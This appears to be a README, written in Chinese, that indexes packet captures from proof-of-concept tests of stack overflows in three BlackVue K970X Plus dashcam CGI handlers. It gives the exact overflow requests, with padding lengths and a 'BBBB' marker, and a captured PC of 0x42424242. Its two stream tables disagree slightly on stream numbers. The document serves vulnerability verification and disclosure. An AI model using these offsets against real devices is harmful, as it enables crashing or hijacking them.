# PCAP 索引 —— BlackVue K970X Plus v1.003

全量包：`../CVE-batch-blackvue-k970x-plus.pcap`（120 包，覆盖 PoC 完整一轮）
拆分包：本目录，一条 CVE 一个文件，按 TCP 流整体切分（请求与响应成对保留）
归属规则只有一份：`tools/split-pcap.sh`，索引与拆分复用同一份，不会各说各话。

抓包方式：`dumpcap`（本机 tcpdump 无 file caps 且无免密 sudo），宿主网桥
`-i any -f "tcp port 18900"`。先起抓包 → 跑 PoC → 等包落盘 → 再停。

校验：`sha256sum -c SHA256SUMS`

---

## 每条判定

| CVE | 组件 | 流号 | 帧数 | 良性响应 | 溢出响应 | 判定 |
|---|---|---|---|---|---|---|
| CVE-2026-150458 | `blackvue_gps.cgi` | 0,1 | 20 | **502** | 502 | 见下注 |
| CVE-2026-151106 | `blackvue_log.cgi` | 5,6 | 20 | 200 | 502 | **PASS** |
| CVE-2026-vod | `blackvue_vod.cgi` | 9,10 | 20 | 200 | 502 | **PASS** |

### 关于 CVE-2026-150458 的 502/502

这个包**不能单独证明溢出**，如实标注：

`blackvue_gps.cgi` 在跑完 `strcpy` 之后会 `scandir("/app/sd/GPS")`，这个调用在
qemu-user 下失败，所以它**良性请求也不吐 CGI 正文**，Boa 一律 502。两个 502 里
哪个是"找不到数据"、哪个是"进程被溢出打死"，从 HTTP 层分辨不出来。

它的控制流劫持证据在包里没有、也不该有——那是从 qemu 的 gdb stub 读 PC 得出的，
由 `poc/verify-pc.py` 在运行时现场取证，`poc/poc.py` 会自动调用它：

```
faulting pc  : 0x42424242
REPRO_VERDICT: PASS blackvue_gps.cgi: saved return address overwritten, pc=0x42424242 == marker
```

所以这一条的完整证据链是 PC 取证 + 本 pcap（证明请求确实到达了服务端、
服务端存活），而不是本 pcap 单独成立。**如果把两个 502 当成成功，就是误判。**

### 另外两条为什么 502 算数

它们的良性请求能正常吐头（`v:2.00` / `v:3.00`），同一个 CGI 同一份输入换成超长值
就 502——变的是输入，不是"文件存不存在"，所以 502 归因于进程死亡成立。

---

## 流号对照

| 流 | 请求 | 响应 |
|---|---|---|
| 0 | `GET /index.html` | 200 |
| 1 | `GET /blackvue_gps.cgi?del=/app/sd/BlackVue` | 502 |
| 2 | `GET /blackvue_gps.cgi?del=` + 476×`A` + `BBBB` | 502 |
| 3 | `GET /index.html` | 200 |
| 4 | `GET /index.html` | 200 |
| 5 | `GET /blackvue_log.cgi?path=d:` | 200 |
| 6 | `GET /blackvue_log.cgi?path=d:` + 132×`A` + `BBBB` | 502 |
| 7 | `GET /index.html` | 200 |
| 8 | `GET /index.html` | 200 |
| 9 | `GET /blackvue_vod.cgi?path=d:` | 200 |
| 10 | `GET /blackvue_vod.cgi?path=d:` + 148×`A` + `BBBB` | 502 |
| 11 | `GET /index.html` | 200 |

`/index.html` 前后各测一轮，用来证明 Boa 进程本身没死——死的只有 CGI 子进程。

第 04 条（DMC FOTA，TCP 9772）**无流量、无文件**：该服务没能起来，没有连接
本身就是结论，见 `analysis/CVE-4-fota-static.txt`。
